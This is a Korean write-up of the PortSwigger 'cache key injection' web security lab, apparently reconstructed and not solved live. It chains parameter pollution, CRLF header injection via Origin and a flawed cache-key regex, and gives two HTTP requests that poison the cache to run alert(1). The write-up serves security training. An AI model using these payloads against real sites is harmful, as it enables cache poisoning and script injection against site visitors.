# 캐시 키 인젝션

- 원문: [Lab](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-cache-key-injection)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

캐시 키 인젝션.

## 풀이

네 가지 동작을 결합한다: ① `/login` 리다이렉트가 결함 정규식으로 `utm_content`를 키에서 제외 → unkeyed 콘텐츠 추가 가능, ② `/js/localize.js`가 `lang`을 URL 인코딩 없이 쓰는 client-side 파라미터 폴루션, ③ `cors=1`일 때 `Origin` 헤더로 응답 헤더 주입, ④ `Pragma: x-get-cache-key`로 확인한 cache key injection.

두 요청으로 캐시를 오염시킨다:

```
GET /js/localize.js?lang=en?utm_content=z&cors=1&x=1 HTTP/2
Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)$$$$
```

```
GET /login?lang=en?utm_content=x%26cors=1%26x=1$$origin=x%250d%250aContent-Length:%208%250d%250a%250d%250aalert(1)$$%23 HTTP/2
```

> 주입하는 origin 헤더는 HTTP/2 규격상 소문자여야 한다.

이러면 `/login?lang=en`이 오염된 `localize.js` import를 가진 로그인 페이지로 리다이렉트되며 `alert(1)`이 실행된다.

## 포인트

- 캐시 키에서 제외된 파라미터(결함 정규식)에 unkeyed 콘텐츠를 실어 응답 헤더 주입 → 캐시 오염.
- 여러 웹 취약점(파라미터 폴루션·헤더 주입·캐시 키 주입)을 한 체인으로 엮는 EXPERT 랩.
